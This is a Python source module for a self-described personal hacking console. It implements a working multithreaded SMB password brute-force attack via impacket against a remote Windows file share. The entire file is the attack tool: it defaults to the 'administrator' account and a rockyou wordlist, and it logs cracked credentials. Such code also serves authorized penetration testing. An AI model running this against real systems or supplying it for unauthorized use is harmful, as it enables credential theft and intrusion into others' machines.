# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_smb_brute.py — NEW FILE. SMB brute via impacket.
import threading
import queue as _q
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "cred_smb_brute",
    "category": "creds",
    "description": "SMB brute — Windows file share auth (needs impacket)",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "RHOST": None,
    "RPORT": "445",
    "USER": "administrator",
    "DOMAIN": "",
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "DELAY": "0.3",
    "MAX_ATTEMPTS": "1000",
    "THREADS": "2",
    "TIMEOUT": "10",
}
REQUIRED = ["RHOST", "WORDLIST"]

_lock = threading.Lock()
_state = {"found": False, "attempts": 0, "stop": False}


def _try_one(host, port, user, domain, password, timeout, findings):
    if _state["stop"]:
        return False
    try:
        from impacket.smbconnection import SMBConnection
        conn = SMBConnection(host, host, sess_port=int(port), timeout=timeout)
        conn.login(user, password, domain)
        with _lock:
            found(f"Username - {user} and Password - {password} found.")
            _state["found"] = True
            if findings:
                findings.add_cred(user, password, host, service="smb")
            _state["stop"] = True
        conn.logoff()
        return True
    except Exception:
        return False


def _worker(host, port, user, domain, q, delay, timeout, max_attempts, findings):
    while not _state["stop"]:
        try:
            pw = q.get(timeout=2)
        except Exception:
            return
        if pw is None:
            return
        with _lock:
            if _state["attempts"] >= max_attempts:
                _state["stop"] = True
                return
            _state["attempts"] += 1
        _try_one(host, port, user, domain, pw, timeout, findings)
        time.sleep(delay)
        q.task_done()


def run(options, findings=None):
    try:
        from impacket.smbconnection import SMBConnection
    except ImportError:
        err("impacket not installed — install: pip install impacket")
        return

    host = options["RHOST"].strip()
    port = options.get("RPORT", "445")
    user = options.get("USER", "administrator")
    domain = options.get("DOMAIN", "")
    wl = options["WORDLIST"]
    delay = float(options.get("DELAY", "0.3"))
    max_attempts = int(options.get("MAX_ATTEMPTS", "1000"))
    threads = max(1, min(4, int(options.get("THREADS", "2"))))
    timeout = int(options.get("TIMEOUT", "10"))

    module("SMB BRUTE FORCE")
    info(f"Target: {host}:{port}  |  user: {user}  |  domain: {domain or '(none)'}")

    try:
        with open(wl, "r", encoding="latin-1") as f:
            pwds = [l.strip() for l in f if l.strip()][:max_attempts]
    except Exception as e:
        err(f"wordlist error: {e}")
        return
    info(f"loaded {len(pwds)} passwords")

    _state.update({"found": False, "attempts": 0, "stop": False})
    q = _q.Queue()
    for p in pwds:
        q.put(p)
    workers = []
    for _ in range(threads):
        t = threading.Thread(target=_worker,
                             args=(host, port, user, domain, q, delay, timeout, max_attempts, findings),
                             daemon=True)
        t.start()
        workers.append(t)

    start = time.time()
    for t in workers:
        t.join()
    elapsed = time.time() - start

    divider()
    if _state["found"]:
        success(f"SMB brute — cracked ({_state['attempts']} attempts, {elapsed:.1f}s)")
    else:
        info(f"SMB brute — {_state['attempts']} attempts, no match ({elapsed:.1f}s)")
